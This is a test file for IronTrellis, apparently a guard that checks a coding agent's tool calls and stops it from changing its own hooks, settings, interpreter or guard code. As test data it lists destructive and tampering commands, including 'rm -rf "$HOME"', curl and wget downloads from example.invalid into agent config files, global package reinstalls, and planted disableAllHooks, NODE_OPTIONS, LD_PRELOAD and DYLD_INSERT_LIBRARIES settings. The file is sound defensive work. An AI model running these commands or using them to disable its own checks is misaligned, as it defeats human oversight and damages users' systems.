  const { configProtection } = await import("../dist/index.js");
  assert.notEqual(configProtection([s.project], "Write", { file_path: join(hooksRoot, "dist", "cli.js") }, undefined, s.env), undefined);
  assert.equal(configProtection([resolve(hooksRoot, "..", "..")], "Write", { file_path: join(hooksRoot, "dist", "cli.js") }, undefined, s.env), undefined);
  // (vii) the interpreter and launcher: as written (a PATH link) and their real targets.
  // MR-464: where the account cannot make the link, PATH's node is still guarded (Windows: every PATH candidate before node's folder).
  if (!fileLinkOrPremise(process.execPath, join(s.bin, "node"))) writeFileSync(join(s.bin, "node"), ""); // a stand-in where no link can be made
  s.denied("Write", { file_path: join(s.bin, "node"), content: "" }, "PATH's node");
  s.denied("Write", { file_path: realpathSync(process.execPath), content: "" }, "the real node");
  s.denied("Bash", { command: `cp /bin/true ${join(s.bin, "node")}` }, "cp over PATH's node");
  // Parents: moving or deleting a folder that holds any of it (shell: best effort).
  s.denied("Delete", { path: s.project }, "Delete the project");
  for (const command of [`mv ${s.project} ${s.root}/moved`, "mv .claude .claude-old", 'rm -rf "$HOME"', "rm -rf ~/.claude", `rm -rf ${s.config}`, "find . -name x -delete",
    "rsync -a --delete empty/ ~/", "git clean -fdx", "git stash -u", "git -C . stash push --include-untracked", "tar -xf x.tar -C .claude"]) s.denied("Bash", { command }, command);
  // Shell writers naming a configuration path, or a bare settings name (after cd).
  for (const command of ["ditto x .claude/settings.json", "curl -o .claude/settings.local.json https://example.invalid/x", "wget -O ~/.claude.json https://example.invalid/x",
    "install -m 644 x .mcp.json", "cd .claude && echo '{}' > settings.json", "cd ~ && cp x .claude.json"]) s.denied("Bash", { command }, command);
  // Any other tool naming it; the explicit no-write tools may.
  s.denied("mcp__fs__write_file", { path: local, content: "{}" }, "an MCP write tool");
  s.denied("mcp__fs__move", { source: join(s.project, ".claude"), destination: join(s.project, "old") }, "an MCP move of .claude");
  s.notProtected("Read", { file_path: project }, "Read");
  s.notProtected("Grep", { pattern: "hooks", path: join(s.project, ".claude") }, "Grep");
  s.notProtected("TodoWrite", { todos: [{ content: "check .claude/settings.local.json", status: "pending" }] }, "TodoWrite");
  for (const command of ["ls .claude", "cat .claude/settings.json", "git status", 'git commit -m "clean up"', "cp a.txt b.txt", "rm -rf build"]) s.notProtected("Bash", { command }, command);
});

test("the route's project is protected too: a config found further up, one named by IRONTRELLIS_HOOK_CONFIG; the plugin forwards the route's config", { skip: LINUX_ACCOUNT_SKIP }, async (t) => {
  const s = guarded();
  const sub = join(s.project, "sub"), other = join(s.root, "other");
  mkdirSync(sub); mkdirSync(other);
  // rc.4 (MR-586 addendum 9 (a)): the project is found from the EVENT's cwd upwards (src/guard-account-reader.ts matchingEntries), so a call made below the config is the approved project's.
  if (MAC) { const below = s.run(["claude-code", "PreToolUse"], { stdin: JSON.stringify({ ...ev.tool(s, "Write", { file_path: join(sub, ".claude", "settings.local.json"), content: "{}" }, "cc-1", "toolu_below"), cwd: sub }), extra: s.extra }); assertDeny(below, /^IronTrellis · DENY: protected: .*\(PROTECTED_PATH\)$/); }
  s.denied("Write", { file_path: join(sub, ".claude", "settings.local.json"), content: "{}" }, "the route's project below the config", { CLAUDE_PROJECT_DIR: sub });
  const elsewhere = join(s.root, "elsewhere.json"); cpSync(join(s.project, "irontrellis-hook.json"), elsewhere);
  s.denied("Write", { file_path: join(other, ".claude", "settings.local.json"), content: "{}" }, "IRONTRELLIS_HOOK_CONFIG elsewhere", { CLAUDE_PROJECT_DIR: other, IRONTRELLIS_HOOK_CONFIG: elsewhere });
  // The plugin, run from a project below the config, finds it (the route) and the guard uses that config.
  const pluginPart = () => {
    const viaPlugin = s.call("Write", { file_path: join(sub, ".claude", "settings.local.json"), content: "{}" }, { CLAUDE_PROJECT_DIR: sub }, ["plugin", "claude-code", "PreToolUse"]);
    assert.equal(decision(viaPlugin), "deny", viaPlugin.stdout + viaPlugin.stderr);
    if (MAC) assertUnapproved(viaPlugin, "what is certain here: the plugin's entry has no record in this account, and is refused for it, word for word");
    assert.match(viaPlugin.json.hookSpecificOutput.permissionDecisionReason, /protected/, MAC ? NO_PLUGIN_RECORD : undefined);
  };
  if (!MAC) return pluginPart();
  // MR-586 addendum 12 (Fable's classification of 0ede0453): the plugin's part is an F2 named skip, by the frozen route list, once the
  // plugin route is no longer listed; while it is listed the part runs. The hook-route parts above stay asserted.
  await t.test(PLUGIN_PART, { skip: droppedPluginRouteSkip(["plugin", "claude-code", "PreToolUse"]) }, pluginPart);
});

test("a session admitted under the plugin route whose config vanishes or changes is refused, never undecided; in rc.4 the event's cwd picks the project (a call from outside the approved project is refused, whatever CLAUDE_PROJECT_DIR names)", { skip: LINUX_ACCOUNT_SKIP }, async (t) => {
  /** The rc.3 body (a session ADMITTED on the plugin route), after init: what a Windows host runs, and the plugin route's part on macOS while that route is listed. */
  const admittedUnderPlugin = (s) => {
    s.plugin("SessionStart", ev.start(s));
    const record = join(s.state, "route-sessions", `${createHash("sha256").update("cc-1", "utf8").digest("hex")}.json`);
    assert.equal(JSON.parse(readFileSync(record, "utf8")).state, "plugin");
    assertOwnerOnly(record);
    const config = join(s.project, "irontrellis-hook.json"), aside = join(s.root, "aside.json");
    renameSync(config, aside); // git clean -fdx, git stash -u, a rename of the project: the config is gone
    assertDeny(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" })), /admitted under the plugin route .* gone/);
    assert.equal(s.plugin("Stop", ev.stop(s)).code, 1, "a warning on the other events");
    assertQuiet(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" }, "cc-other")), "another session is undecided");
    renameSync(aside, config);
    assert.doesNotMatch(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" })).stdout, /admitted under/);
    // A different config for the same session: refused too.
    const elsewhere = join(s.root, "elsewhere.json"); cpSync(config, elsewhere);
    assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "ls" }), { IRONTRELLIS_HOOK_CONFIG: elsewhere }), /admitted under the plugin route .* now using/);
    // The event's cwd (it follows the agent's cd) never selects the project: CLAUDE_PROJECT_DIR does.
    const unconfigured = join(s.root, "unconfigured"); mkdirSync(unconfigured);
    assertDeny(s.plugin("PreToolUse", { ...ev.tool(s, "Bash", { command: "ls" }), cwd: unconfigured }), /IronTrellis · DENY/);
    // SessionEnd forgets the session's route.
    s.plugin("SessionEnd", { session_id: "cc-1", cwd: s.project, hook_event_name: "SessionEnd", reason: "exit" });
    assert.equal(existsSync(record), false);
  };
  if (!MAC) { const s = sandbox(); s.init("write-file"); admittedUnderPlugin(s); return; }
  // rc.4 (MR-586 addendum 9 (a); addendum 12, Fable's classification of 780ecf96). On the hook route (the one a record can be
  // made for here): a session whose project file vanishes or changes is refused for the account record on every event, and so
  // is any other session (there is no "undecided": MR-545 addendum 01 F6, a bound file deleted or changed REFUSES); with the
  // approved bytes back it is decided again.
  const a = sandbox();
  a.init("write-file");
  assert.equal(a.hook("SessionStart", ev.start(a)).code, 0, "the session starts on the hook route");
  const record = join(a.state, "route-sessions", createHash("sha256").update("cc-1", "utf8").digest("hex") + ".json");
  assert.equal(JSON.parse(readFileSync(record, "utf8")).state, "hook", "the session's route record");
  assertOwnerOnly(record);
  const config = join(a.project, "irontrellis-hook.json"), aside = join(a.root, "aside.json"), write = (session, id) => a.hook("PreToolUse", ev.tool(a, "Write", { file_path: join(a.project, "a.txt"), content: "x" }, session, id));
  assert.equal(write("cc-1", "toolu_a").code, 0, "premise: the granted Write is let through");
  renameSync(config, aside);
  assertUnapproved(write("cc-1", "toolu_b"), "the config is gone");
  assertSessionRefused(a.hook("Stop", ev.stop(a)), CONFIG_UNVERIFIED, "Stop, the config gone");
  assertUnapproved(write("cc-other", "toolu_c"), "another session, the config gone: refused too, never left to the host");
  renameSync(aside, config);
  assert.equal(write("cc-1", "toolu_d").code, 0, "the approved bytes back: decided again");
  const bytes = readFileSync(config, "utf8");
  writeFileSync(config, bytes + "\n");
  assertUnapproved(write("cc-1", "toolu_e"), "the config changed (one byte more)");
  writeFileSync(config, bytes);
  // The event's cwd picks the project (the reverse of rc.3, where CLAUDE_PROJECT_DIR did): MR-545 addendum 04 item 5 (the record
  // is selected "using the event's physical project (the realpath of the host-supplied cwd)"), addendum 09 item 3, addendum 11;
  // src/guard-account-reader.ts selectAccountForEvent. Every call below is made by a hook process whose own working directory
  // is the approved project; only the event's cwd and the caller's CLAUDE_PROJECT_DIR vary.
  const unconfigured = join(a.root, "unconfigured"), below = join(a.project, "below"); mkdirSync(unconfigured); mkdirSync(below);
  const from = (cwd, id, extra) => a.run(["claude-code", "PreToolUse"], { stdin: JSON.stringify({ ...ev.tool(a, "Write", { file_path: join(a.project, "a.txt"), content: "x" }, "cc-1", id), cwd }), extra });
  assertUnapproved(from(unconfigured, "toolu_f"), "the event's cwd outside the approved project, CLAUDE_PROJECT_DIR naming the approved project: refused for the account record");
  assert.equal(from(a.project, "toolu_g", { CLAUDE_PROJECT_DIR: unconfigured }).code, 0, "the event's cwd the approved project, CLAUDE_PROJECT_DIR naming a folder outside it: decided for the approved project (the granted Write is let through)");
  assert.equal(from(below, "toolu_h", { CLAUDE_PROJECT_DIR: unconfigured }).code, 0, "the event's cwd a folder below the approved project: the approved project's");
  assertUnapproved(from(unconfigured, "toolu_i", { CLAUDE_PROJECT_DIR: unconfigured }), "cwd and CLAUDE_PROJECT_DIR both outside: refused");
  a.hook("SessionEnd", { session_id: "cc-1", cwd: a.project, hook_event_name: "SessionEnd", reason: "exit" });
  assert.equal(existsSync(record), false, "SessionEnd forgets the session's route");
  // The plugin route's part (MR-586 addendum 12): a session ADMITTED on the plugin route. An F2 named skip, by the frozen route
  // list, once the plugin route is no longer listed; while it is listed the part runs and states its premise.
  await t.test(PLUGIN_PART, { skip: droppedPluginRouteSkip(["plugin", "claude-code", "SessionStart"]) }, () => {
    const p = sandbox();
    p.init("write-file");
    const started = p.plugin("SessionStart", ev.start(p, "cc-premise"));
    assert.equal(started.code, 0, "premise: a session is admitted under the plugin route: " + NO_PLUGIN_RECORD + ": " + started.stderr);
    admittedUnderPlugin(p);
  });
});

test("rc.4, no account record (there is no undecided and no declined state): the agent cannot set IronTrellis up through the plugin's entry: a Write of irontrellis-hook.json or of the runtime pin and pin-runtime are refused for the account, choose --decline is refused and records nothing (MR-545 item 4; addendum 01 F5; addendum 04 item 2)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): no "undecided" and no "declined". In a project with no account record every tool call
    // through the plugin's entry is refused for the account, so the agent still cannot set IronTrellis up; a decline is not recorded.
    const a = sandbox();
    const attempts = [["a Write of irontrellis-hook.json", "Write", { file_path: join(a.project, "irontrellis-hook.json"), content: "{}" }], ["a redirection into irontrellis-hook.json", "Bash", { command: "echo '{}' > irontrellis-hook.json" }],
      ["a Write of the runtime pin", "Write", { file_path: join(a.state, "plugin-runtime"), content: "/x\n/y\n" }], ["pin-runtime", "Bash", { command: "irontrellis-hook pin-runtime" }]];
    for (const [what, tool, input] of attempts) assertUnapproved(a.plugin("PreToolUse", ev.tool(a, tool, input)), what);
    assertChoiceRefused(a.run(["choose", "--decline"]), CHOICE_REFUSED, "choose --decline");
    for (const [what, tool, input] of attempts) assertUnapproved(a.plugin("PreToolUse", ev.tool(a, tool, input)), what + ", after the refused decline");
    for (const name of ["irontrellis-hook.json"]) assert.equal(entryAt(join(a.project, name)), undefined, "no " + name + " was written");
    assert.equal(entryAt(join(a.state, "plugin-runtime")), undefined, "no runtime pin was written");
    return;
  }
  const s = sandbox();
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "irontrellis-hook.json"), content: "{}" })), /user's act/);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "echo '{}' > irontrellis-hook.json" })), /user's act/);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.state, "plugin-runtime"), content: "/x\n/y\n" })), /user's act/);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Bash", { command: "irontrellis-hook pin-runtime" })), /^IronTrellis · DENY: installation policy: only you, the human operator, may set IronTrellis up/);
  assert.equal(s.run(["choose", "--decline"]).code, 0);
  assertDeny(s.plugin("PreToolUse", ev.tool(s, "Write", { file_path: join(s.project, "irontrellis-hook.json"), content: "{}" })), /user's act/);
});

// ---------------------------------------------------------------- hardening 3

test("nested Claude Code configuration, the shell's read-only rule, package managers, Monitor and MCP moves, the checkout-only exemption", { skip: LINUX_ACCOUNT_SKIP }, async () => {
  const s = guarded();
  // P0: a .claude segment, .claude.json or .mcp.json anywhere under the project (Claude Code discovers nested skills).
  for (const file of [join(s.project, "sub", ".claude", "skills", "x", "SKILL.md"), join(s.project, "a", "b", ".mcp.json"), join(s.project, "c", ".claude.json"), join(s.root, "elsewhere", ".claude", "agents", "a.md")]) s.denied("Write", { file_path: file, content: "" }, file);
  s.notProtected("Write", { file_path: join(s.config, "projects", "p", "memory", "m.md"), content: "x" }, "auto memory, still exempt");
  s.notProtected("Write", { file_path: join(s.project, "src", "claude.md"), content: "x" }, "a name without the dot segment");
  // P1-5: a shell segment naming configuration may only read it.
  for (const command of ["touch .claude/x", "mkfifo .claude/settings.local.json", "mknod .mcp.json p", "sed -n 1p .claude/settings.json", "awk 1 .claude/settings.json", "vim sub/.claude/skills/x/SKILL.md", "python3 -c pass .claude", "git checkout -- .claude", "env A=1 touch .mcp.json"]) s.denied("Bash", { command }, command);
  for (const command of ["cat .claude/settings.json", "head -5 .mcp.json", "grep -r hooks .claude", "jq . .claude/settings.json", "git log -- .claude", "git diff .claude/settings.json", "wc -l .claude/settings.json", "ls -la sub/.claude"]) s.notProtected("Bash", { command }, command);
  // P1-4: package managers that could replace the guard or its node (best effort).
  for (const command of ["npm install -g @ramex-labs/irontrellis-hooks@latest", "npm i -g left-pad", "npm uninstall @ramex-labs/irontrellis-hooks", "npm link", "pnpm add -g x", "yarn global add x", "bun remove -g x",
    "brew upgrade", "brew upgrade node", "brew uninstall node@22", "brew unlink node", "sudo npm install -g x"]) s.denied("Bash", { command }, command);
  for (const command of ["npm install", "npm i lodash", "pnpm add -D typescript", "brew install jq", "brew upgrade jq", "npm test"]) s.notProtected("Bash", { command }, command);
  // An option with a value before the subcommand does not hide it; one that is not known is read with a value and without.
  for (const command of ["npm --prefix /usr/local install -g x", "npm --prefix /usr/local install @ramex-labs/irontrellis-hooks", "npm --loglevel silent install -g @ramex-labs/irontrellis-hooks",
    "npm --loglevel=silent install -g x", "pnpm -C client add -g x", "yarn --cwd client global add x", "bun --cwd client add -g x", "brew --prefix x upgrade node", "npm --some-option x install -g y", "npm -g --some-option install x",
    "npm install --prefix client"]) s.denied("Bash", { command }, command);
  for (const command of ["npm --loglevel silent test", "npm --prefix client run build", "pnpm -C client build", "yarn --cwd client test", "npm --prefix client install", "npm --prefix ../irontrellis-site install", "npm --silent run link",
    "pnpm --filter web run global", "pnpm -w run link", "npm --some-option x run build", "npm --workspace web install lodash", "brew --verbose install jq"]) s.notProtected("Bash", { command }, command);
  // P2: Monitor runs commands; an MCP tool that moves or deletes may not take a folder holding a guarded path.
  s.denied("Monitor", { command: "rm -rf .claude" }, "Monitor");
  s.denied("mcp__fs__move_file", { source: s.project, destination: join(s.root, "moved") }, "an MCP move of the project");
  s.notProtected("mcp__fs__list_directory", { path: s.project }, "an MCP listing of the project");
  // ... and a folder holding the IronTrellis history (kept outside the home) cannot be moved either.
  s.denied("Bash", { command: `mv ${dirname(historyOf(s))} ${s.root}/moved-history` }, "the history's folder");
  // P1-1: the code exemption is for the IronTrellis checkout only (its root package.json is the workspace), not its node_modules.
  const { configProtection } = await import("../dist/index.js");
  const hooksRoot = resolve(dirname(BIN), ".."), write = { file_path: join(hooksRoot, "dist", "cli.js") };
  assert.equal(configProtection([resolve(hooksRoot, "..", "..")], "Write", write, undefined, s.env), undefined, "the checkout");
  assert.notEqual(configProtection([resolve(hooksRoot, "..")], "Write", write, undefined, s.env), undefined, "a folder that is not the workspace");
  assert.notEqual(configProtection([hooksRoot], "Write", write, undefined, s.env), undefined, "the hooks package as a project");
});

test("FIFOs are refused, not read: a settings file or a config that is a FIFO does not hang the guard", () => {
  if (ACCOUNT_HOST) {
    const a = sandbox();
    a.init("write-file");
    mkdirSync(join(a.project, ".claude"), { recursive: true });
    const made = spawnSync("/usr/bin/mkfifo", [join(a.project, ".claude", "settings.local.json")]); assert.equal(made.status, 0, made.stderr?.toString());
    const status = spawnSync(process.execPath, [BIN, "choose", "--status"], { cwd: a.project, input: "", encoding: "utf8", env: a.env, timeout: 15_000 });
    assert.notEqual(status.error?.code, "ETIMEDOUT", "choose --status did not hang on the FIFO");
    assert.equal(status.signal, null, "choose --status returned");
    assertNoRecordStatus(status, false, "choose --status with a FIFO where the local settings would be");
    return;
  }
  const s = sandbox();
  s.init("write-file");
  mkdirSync(join(s.project, ".claude"), { recursive: true });
  // MR-464: Windows has no FIFO in the file system (a named pipe lives under \\.\pipe\, never at a project path), so nothing there
  // can hang a read; the same refusal of a file that is not regular is checked with what Windows can put there, a folder.
  const fifo = (path) => {
    if (WINDOWS) { mkdirSync(path); return; }
    const r = spawnSync("/usr/bin/mkfifo", [path]); assert.equal(r.status, 0, r.stderr?.toString());
  };
  fifo(join(s.project, ".claude", "settings.local.json"));
  const timed = (args, stdin, extra) => spawnSync(process.execPath, [BIN, ...args], { cwd: s.project, input: stdin, encoding: "utf8", env: { ...s.env, ...extra }, timeout: 15_000 });
  const status = timed(["choose", "--status"], "");
  assert.equal(status.signal, null, "choose --status returned"); assert.match(status.stdout, /route:\s+plugin/);
  s.plugin("SessionStart", ev.start(s));
  const call = timed(["plugin", "claude-code", "PreToolUse"], JSON.stringify(ev.tool(s, "Bash", { command: "ls" })));
  assert.equal(call.signal, null, "the plugin returned"); assert.equal(call.status, 2); assert.equal(call.stdout, ""); assert.match(call.stderr, /^\nIronTrellis · DENY: /);
  // The config itself replaced by a FIFO: refused (cannot read it), promptly.
  const other = join(s.root, "fifo-project"); mkdirSync(other); fifo(join(other, "irontrellis-hook.json"));
  const viaFifo = timed(["claude-code", "PreToolUse"], JSON.stringify({ ...ev.tool(s, "Bash", { command: "ls" }), cwd: other }), { CLAUDE_PROJECT_DIR: other });
  assert.equal(viaFifo.signal, null, "the hook returned"); assert.equal(viaFifo.status, 2, viaFifo.stdout); assert.match(viaFifo.stderr, /not a regular file/);
});

test("the hook route: the wrapper refuses a missing node or launcher; the route's project picks the config and is protected without CLAUDE_PROJECT_DIR; init warns about planted settings", () => {
  const s = sandbox();
  // MR-464: POSIX, install's /bin/sh wrapper; Windows, the exec form (no shell), whose failures the host refuses (onFailure).
  const runEntry = (node, launcher, event) => runHookEntry(hookEntryProgram, node, launcher, event, { cwd: s.project, env: s.env });
  assertFailureRefused(runEntry(process.execPath, join(s.root, "gone", "bin", "irontrellis-hook.mjs"), "PreToolUse"), "PreToolUse", BLOCK_ON_FAILURE, "a missing launcher blocks the tool call");
  assert.equal(runEntry(process.execPath, join(s.root, "gone", "bin", "irontrellis-hook.mjs"), "Stop").status, 1, "and only warns on the other events");
  assert.ok(!BLOCK_ON_FAILURE.includes("Stop"), "Stop's entry does not block on a failure");
  assertFailureRefused(runEntry(join(s.root, "no-node"), realpathSync(BIN), "PreToolUse"), "PreToolUse", BLOCK_ON_FAILURE, "a missing node blocks the tool call");
  // Planted settings before init: warned about.
  s.settings(join(s.project, ".claude", "settings.local.json"), { disableAllHooks: true, env: { NODE_OPTIONS: "--require /tmp/x.js" } });
  const init = s.run(["init", "--agent", "claude-code"]);
  assert.equal(init.code, 0, init.stderr);
  assert.match(init.stdout + init.stderr, /disableAllHooks": true/); assert.match(init.stdout + init.stderr, /gives the hooks NODE_OPTIONS: check that you set it yourself/); // post5-10: one sentence by default
  rmSync(join(s.project, ".claude", "settings.local.json"));
  s.hook("SessionStart", ev.start(s));
  // The route's project picks the config: the event's cwd (with a broken config of its own) does not.
  const other = join(s.root, "other"); mkdirSync(other); writeFileSync(join(other, "irontrellis-hook.json"), "{ broken");
  const away = join(s.root, "away"); mkdirSync(away);
  const fromAway = bounded(spawnSync(process.execPath, [BIN, "claude-code", "PreToolUse"], { cwd: away, input: JSON.stringify({ ...ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" }), cwd: other }), encoding: "utf8", env: s.env, timeout: LIMIT_MS }), "the launcher (PreToolUse, from away)");
  assert.doesNotMatch(fromAway.stdout + fromAway.stderr, /broken|not valid JSON/, "the project's config was used");
  // Without CLAUDE_PROJECT_DIR, a config named elsewhere still protects the hook's own project.
  const elsewhere = join(s.root, "elsewhere.json"); cpSync(join(s.project, "irontrellis-hook.json"), elsewhere);
  const { CLAUDE_PROJECT_DIR: _drop, ...noProject } = s.env;
  const near = bounded(spawnSync(process.execPath, [BIN, "claude-code", "PreToolUse"], { cwd: away, input: JSON.stringify({ ...ev.tool(s, "Write", { file_path: join(away, ".claude", "settings.local.json"), content: "{}" }), cwd: away }), encoding: "utf8", env: { ...noProject, IRONTRELLIS_HOOK_CONFIG: elsewhere }, timeout: LIMIT_MS }), "the launcher (PreToolUse, near)");
  assert.equal(near.status, 2, near.stdout + near.stderr); assert.equal(near.stdout, ""); assert.match(near.stderr, /^\nIronTrellis · DENY: /);
});

// ---------------------------------------------------------------- hardening 4

test("hardening 4: node_modules anywhere, glued redirections, reading programs that write, extraction into the cwd, runners and shells before a package manager", { skip: LINUX_ACCOUNT_SKIP }, async () => {
  const s = guarded();
  // 1. The checkout exemption excludes any node_modules segment, not only the root's.
  const { inIronTrellisCheckout } = await import("../dist/index.js");
  const checkout = join(s.root, "checkout"); mkdirSync(join(checkout, "packages", "x", "node_modules", "dep"), { recursive: true });
  writeFileSync(join(checkout, "package.json"), JSON.stringify({ name: "irontrellis-workspace" }));
  assert.equal(inIronTrellisCheckout([checkout], join(checkout, "packages", "hooks", "dist", "cli.js")), true);
  assert.equal(inIronTrellisCheckout([checkout], join(checkout, "packages", "x", "node_modules", "dep", "index.js")), false, "a nested node_modules");
  assert.equal(inIronTrellisCheckout([checkout], join(checkout, "node_modules", "@ramex-labs", "irontrellis-hooks", "dist", "cli.js")), false, "the root's node_modules");
  assert.equal(inIronTrellisCheckout([s.project], join(s.project, "packages", "hooks", "dist", "cli.js")), false, "not the workspace");
  // 2. A redirection glued to a path.
  for (const command of ["echo x >.claude/settings.json", "echo x >>.mcp.json", "cat a 2>.claude/err", "ls 1>.claude/x", "echo x &>.claude/y", "echo x >sub/.claude/skills/s/SKILL.md"]) s.denied("Bash", { command }, command);
  // ... and to a guarded path that is not a Claude Code name (only the path check sees it).
  const hooksDist = join(resolve(dirname(BIN), ".."), "dist", "cli.js");
  for (const command of [`echo x >${hooksDist}`, `cat a 2>>${hooksDist}`, `echo x >${join(s.pluginRoot, "scripts", "launch.sh")}`]) s.denied("Bash", { command }, command);
  // 3. Reading programs in a form that writes or runs something.
  for (const command of ["sort -o .claude/settings.json a", "sort --output=.claude/x a", "uniq a .claude/x", "xxd -r a .claude/x", "git -c core.pager=x log -- .claude", "git diff --output=.claude/x",
    "git log --output .claude/x", "git grep -O x .claude", "rg --pre ./x foo .claude", "rg --pre-glob '*' foo .claude", "file -C -m .claude/x", "less -o .claude/x a"]) s.denied("Bash", { command }, command);
  for (const command of ["sort .claude/settings.json", "uniq .claude/x", "xxd .claude/x", "git log -- .claude", "rg hooks .claude"]) s.notProtected("Bash", { command }, command);
  // 4. Extraction, patching and checkout into a folder holding Claude Code's configuration (the cwd when no target is named).
  for (const command of ["tar -xf /tmp/x.tar", "unzip /tmp/x.zip", "git apply /tmp/p.diff", "patch -p1 < /tmp/p.diff", "git checkout main", "git switch other", "git restore .", "git stash", "git reset --hard HEAD~1", "git am /tmp/p.mbox"]) s.denied("Bash", { command }, command);
  const sub = join(s.project, "sub2"); mkdirSync(join(sub, ".claude"), { recursive: true });
  const elsewhere = join(s.root, "plain"); mkdirSync(elsewhere);
  s.denied("Bash", { command: `tar -xf /tmp/x.tar -C ${sub}` }, "tar into a folder with a .claude");
  s.notProtected("Bash", { command: `tar -xf /tmp/x.tar -C ${elsewhere}` }, "tar into a plain folder elsewhere");
  s.notProtected("Bash", { command: "git reset HEAD~1" }, "a soft reset");
  s.notProtected("Bash", { command: "tar -czf /tmp/out.tar build" }, "creating an archive");
  // 6. Runners with option values, assignments, --prefix and shells before a package manager.
  for (const command of ["nice -n 5 npm i -g x", "timeout 30 npm install -g x", "timeout -s KILL 30 npm i -g x", "stdbuf -oL npm i -g x", "npm_config_global=true npm install x", "npm install --prefix /usr/local x",
    'bash -c "npm i -g x"', "sh -c 'brew upgrade'", "sudo -u root npm i -g x", "env -u HOME npm i -g x"]) s.denied("Bash", { command }, command);
  s.notProtected("Bash", { command: "nice -n 5 npm test" }, "nice npm test");
});

test("hardening 4: the guard failing on PreToolUse is a refusal on both routes (a crash, a deleted dist/); init warns about DYLD_ and LD_PRELOAD", { skip: LINUX_ACCOUNT_SKIP_BUT_LAUNCH_PART }, (t) => {
  const s = sandbox();
  const crash = join(s.root, "crash-hooks"); mkdirSync(join(crash, "bin"), { recursive: true });
  writeFileSync(join(crash, "package.json"), JSON.stringify({ name: "@ramex-labs/irontrellis-hooks" }));
  writeFileSync(join(crash, "bin", "irontrellis-hook.mjs"), "import './missing-dist.js';\n"); // like a deleted dist/: the import throws, exit 1
  const launcher = join(realpathSync(crash), "bin", "irontrellis-hook.mjs");
  // The hook route's wrapper: a crash is exit 2 on PreToolUse; the other events pass the guard's own exit code through.
  const runEntry = (node, event) => runHookEntry(hookEntryProgram, node, launcher, event, { cwd: s.project, env: s.env });
  assertFailureRefused(runEntry(process.execPath, "PreToolUse"), "PreToolUse", BLOCK_ON_FAILURE, "a crash on PreToolUse refuses");
  assert.equal(runEntry(process.execPath, "Stop").status, 1, "a crash elsewhere is a warning");
  assertFailureRefused(runEntry(s.root, "PreToolUse"), "PreToolUse", BLOCK_ON_FAILURE, "a directory is not the node");
  // The plugin's launch.sh with the pin on such a launcher (MR-465: with a POSIX sh; on Windows without Git Bash, the premise).
  // The rc.4 body (MR-586 addendum 11 item 4), on a disposable Linux account (launchRow). launch.sh adds no line of its own to a
  // launcher that fails (the rc.3 "the guard failed (exit 1); refusing" is gone): for PreToolUse any exit but 0 or 2 becomes exit
  // 2 (finish), for another event the launcher's exit code passes through (run). So the expected stderr is the crashing
  // launcher's own, taken from the same start without launch.sh: the pinned node, in the guard's clean environment.
  const sh = launchSh(t);
  if (sh !== undefined) launchRow(({ root, project, node, setPin, launch }) => {
    const crashed = launcherPackage(root, "crash-hooks", HOOKS_PACKAGE, "import './missing-dist.js';\n"); // like a deleted dist/, in a package launch.sh accepts (name and version)
    const own = (event) => bounded(spawnSync(GUARD_EXEC_PREFIX[0], [...GUARD_EXEC_PREFIX.slice(1), node, crashed, "plugin", "claude-code", event, "--entry=plugin.v1"], { cwd: project, input: "{}", encoding: "utf8", timeout: LIMIT_MS }), "the crashing launcher, started as launch.sh starts it");
    const ownTool = own("PreToolUse"), ownStop = own("Stop");
    for (const r of [ownTool, ownStop]) { assert.equal(r.status, 1, "premise: the crashing launcher exits 1: " + r.stderr); assert.equal(r.stdout, "", "premise: and prints nothing on standard output"); assert.match(r.stderr, /ERR_MODULE_NOT_FOUND/, "premise: for the import that is gone"); }
    setPin(crashed);
    const refused = launch();
    assert.deepEqual({ status: refused.status, stdout: refused.stdout, stderr: refused.stderr }, { status: 2, stdout: "", stderr: ownTool.stderr }, "a crash on PreToolUse refuses: exit 2, nothing on stdout, the launcher's own error and no line added");
    const stop = launch({}, "Stop", JSON.stringify({ session_id: "route-launch", cwd: project, hook_event_name: "Stop", stop_hook_active: false }));
    assert.deepEqual({ status: stop.status, stdout: stop.stdout, stderr: stop.stderr }, { status: 1, stdout: "", stderr: ownStop.stderr }, "a crash elsewhere is a warning: the launcher's exit 1 and its own error");
  });
  // 7. init warns about DYLD_* and LD_PRELOAD in the settings' env.
  s.settings(join(s.project, ".claude", "settings.json"), { env: { DYLD_INSERT_LIBRARIES: "/tmp/x.dylib", LD_PRELOAD: "/tmp/x.so" } });
  const init = s.run(["init", "--agent", "claude-code"]);
  assert.equal(init.code, 0, init.stderr); assert.match(init.stdout + init.stderr, /gives the hooks DYLD_INSERT_LIBRARIES, LD_PRELOAD: check that you set them yourself/);
  assert.match(s.run(["init", "--agent", "claude-code", "--force", "--verbose"]).stderr, /DYLD_INSERT_LIBRARIES, LD_PRELOAD in "env"/, "--verbose: the full warning");
});

test("failOpen (the user's explicit choice) passes a load error on PreToolUse with a warning through both routes; off, it refuses; a guard that cannot start refuses either way", { skip: LINUX_ACCOUNT_SKIP }, (t) => {
  const s = sandbox();
  s.init("write-file");
  s.hook("SessionStart", ev.start(s));
  const configFile = join(s.project, "irontrellis-hook.json"), config = JSON.parse(readFileSync(configFile, "utf8"));
  const history = MAC ? unopenableHistory(s) : unreadableHistory(s); // a genuine read failure (macOS: EACCES; elsewhere ENOTREGULAR); the pinned history remains retained
  const call = JSON.stringify(ev.tool(s, "Write", { file_path: join(s.project, "a.txt"), content: "x" }));
  // MR-464: the hook route as the host runs it (Windows: the exec form); MR-465: the plugin route with a POSIX sh, if any.
  const viaWrapper = (launcher = realpathSync(BIN)) => runHookEntry(hookEntryProgram, process.execPath, launcher, "PreToolUse", { cwd: s.project, input: call, env: s.env });
  launchPartUnreachable(t); // MR-586 addendum 18: this row's launch.sh part is an F2 named skip (the plugin route is ruled dropped; it has no rc.4 body: support/dropped-route.mjs pluginPartWithoutBodySkip): a named skipped subtest, never a pass
